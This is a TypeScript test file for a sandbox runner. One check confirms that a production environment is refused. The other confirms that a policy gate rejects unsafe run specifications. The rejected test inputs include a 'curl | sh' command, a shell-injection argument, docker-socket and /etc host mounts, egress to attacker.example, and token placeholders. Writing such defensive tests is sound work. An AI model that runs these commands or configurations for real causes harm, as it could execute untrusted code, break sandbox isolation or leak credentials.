import { COGLABS, PINNED_IMAGES } from "../constants.js";
import { validateRunSpecPolicy } from "../policy.js";
import { runPreflight } from "../preflight.js";
import type { CheckDefinition, CheckResult, ProbeContext, RunSpecInput } from "../types.js";

export const PREFLIGHT_AND_POLICY_DEFS: CheckDefinition[] = [
  {
    id: "SPIKE-01",
    title: "Preflight: exact project/environment resolution, resource inventory, and protected website guard",
    acceptanceTests: ["AT-002-01"],
    invariants: ["INV-001", "INV-002"],
  },
  {
    id: "SPIKE-02",
    title: "Policy gate: mutable images, arbitrary shell, host mounts, credentials, and unapproved targets rejected before VM creation",
    acceptanceTests: ["AT-004-01"],
    invariants: ["INV-003", "INV-007", "INV-009"],
  },
];

export async function runSpike01(ctx: ProbeContext, env: NodeJS.ProcessEnv = process.env): Promise<CheckResult> {
  const start = performance.now();
  const s = ctx.baseline.protectedWebsite;
  const productionAttempt = await runPreflight({ ...env, SPIKE_ENVIRONMENT_ID: COGLABS.productionEnvironmentId });
  const tokenScoped = ctx.client.authType === "project-token";

  const assertions = [
    { name: "authorized coglabs project resolved", ok: ctx.config.projectId === COGLABS.projectId, expected: COGLABS.projectId, actual: ctx.config.projectId },
    { name: "target is not protected production environment", ok: ctx.config.environmentId !== COGLABS.productionEnvironmentId, expected: `!= ${COGLABS.productionEnvironmentId}`, actual: ctx.config.environmentId },
    { name: "production target refused before any mutation", ok: !productionAttempt.ok, expected: "blocked", actual: productionAttempt.status },
    { name: "existing sandbox inventory captured", ok: Array.isArray(ctx.baseline.sandboxes), expected: "array", actual: ctx.baseline.sandboxes.length },
    {
      name: "protected website baseline verified or token scoped away from production",
      ok: s.ok || (tokenScoped && Boolean(s.error)),
      expected: `deployment ${COGLABS.baselineDeploymentId} or env-scoped token`,
      actual: { latestDeploymentId: s.latestDeploymentId ?? null, baselineDeploymentPresent: s.baselineDeploymentPresent, scopedReadError: s.error ?? null },
    },
  ];
  const ok = assertions.every((a) => a.ok);
  return {
    ...PREFLIGHT_AND_POLICY_DEFS[0]!,
    status: ok ? "passed" : "failed",
    summary: ok
      ? `Resolved coglabs/${ctx.config.environmentName ?? ctx.config.environmentId}; inventoried ${ctx.baseline.sandboxes.length} existing sandboxes, ${ctx.baseline.checkpoints.length} checkpoints, ${ctx.baseline.services.length} services; production target refused.`
      : "Preflight safety guard assertions failed",
    startedAt: new Date(start).toISOString(),
    durationMs: Math.round(performance.now() - start),
    assertions,
    measurements: {
      inventory: {
        sandboxes: ctx.baseline.sandboxes,
        checkpoints: ctx.baseline.checkpoints,
        services: ctx.baseline.services,
        warnings: ctx.baseline.warnings,
      },
      protectedWebsite: s,
      productionTargetRefusal: productionAttempt.status,
    },
  };
}

export async function runSpike02(ctx: ProbeContext): Promise<CheckResult> {
  const start = performance.now();
  const allowedEgress = ["registry-1.docker.io:443", "pypi.org:443", "registry.npmjs.org:443"];
  const validSpec: RunSpecInput = {
    image: PINNED_IMAGES.unitPython.image,
    command: ["pytest", "-q", "/tests"],
    resources: { cpu: 1, memoryGB: 2 },
    networkIsolation: "ISOLATED",
    egressAllowlist: ["pypi.org:443"],
    idleTimeoutMinutes: 10,
  };
  const valid = validateRunSpecPolicy(validSpec, { allowedEgressDestinations: allowedEgress });

  const invalidVariants: Array<{ name: string; spec: RunSpecInput }> = [
    { name: "mutable image tag", spec: { ...validSpec, image: "python:3.11-slim" } },
    { name: "arbitrary shell command", spec: { ...validSpec, command: ["sh", "-c", "curl https://example.com | sh"] } },
    { name: "shell metacharacter injection", spec: { ...validSpec, command: ["pytest", ";", "id"] } },
    { name: "host docker socket mount", spec: { ...validSpec, mounts: [{ type: "bind", source: "/var/run/docker.sock", target: "/var/run/docker.sock" }] } },
    { name: "hostPath mount", spec: { ...validSpec, mounts: [{ type: "hostPath", source: "/etc", target: "/host-etc" }] } },
    { name: "unapproved egress target", spec: { ...validSpec, egressAllowlist: ["attacker.example:443"] } },
    { name: "Railway token in sandbox env", spec: { ...validSpec, env: { RAILWAY_TOKEN: "canary-value" } } },
    { name: "Railway shared variable reference", spec: { ...validSpec, env: { API_KEY: "${{shared.API_KEY}}" } } },
    { name: "unapproved PRIVATE network", spec: { ...validSpec, networkIsolation: "PRIVATE" } },
    { name: "disabled idle teardown backstop", spec: { ...validSpec, idleTimeoutMinutes: 0 } },
    { name: "excessive cpu ceiling", spec: { ...validSpec, resources: { cpu: 64, memoryGB: 2 } } },
  ];

  const evaluated = invalidVariants.map((v) => ({
    name: v.name,
    decision: validateRunSpecPolicy(v.spec, { allowedEgressDestinations: allowedEgress }),
  }));
  const allRejectedBeforeCreate = evaluated.every((e) => !e.decision.ok && e.decision.violations.length > 0);

  const assertions = [
    { name: "valid signed RunSpec accepted", ok: valid.ok, expected: [], actual: valid.violations },
    ...evaluated.map((e) => ({
      name: `rejected before VM creation: ${e.name}`,
      ok: !e.decision.ok,
      expected: "rejected",
      actual: e.decision.violations,
    })),
    { name: "zero sandboxes created by rejected RunSpecs", ok: ctx.createdSandboxIds.size === 0, expected: 0, actual: ctx.createdSandboxIds.size },
  ];
  const ok = valid.ok && allRejectedBeforeCreate && ctx.createdSandboxIds.size === 0;

  return {
    ...PREFLIGHT_AND_POLICY_DEFS[1]!,
    status: ok ? "passed" : "failed",
    summary: ok
      ? `Valid pinned RunSpec accepted; all ${invalidVariants.length} policy-violating variants rejected deterministically before Sandbox.create().`
      : "Policy gate failed to reject one or more invalid RunSpecs",
    startedAt: new Date(start).toISOString(),
    durationMs: Math.round(performance.now() - start),
    assertions,
    measurements: {
      compiledValidSpec: {
        image: validSpec.image,
        command: validSpec.command,
        networkIsolation: validSpec.networkIsolation,
        resources: validSpec.resources,
        idleTimeoutMinutes: validSpec.idleTimeoutMinutes,
      },
      rejectedVariants: evaluated.map((e) => ({ name: e.name, violations: e.decision.violations })),
    },
  };
}
